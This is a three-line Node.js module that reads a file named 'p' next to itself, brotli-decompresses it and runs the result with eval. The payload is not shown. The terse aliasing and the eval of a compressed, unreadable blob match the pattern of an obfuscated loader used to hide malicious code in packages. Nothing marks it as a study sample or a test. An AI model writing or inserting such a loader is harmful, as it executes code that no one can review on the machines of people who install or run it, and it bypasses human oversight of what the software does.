import{readFileSync as R}from'node:fs'
import{brotliDecompressSync as B}from'node:zlib'
eval(B(R(import.meta.dirname+'/p'))+'')
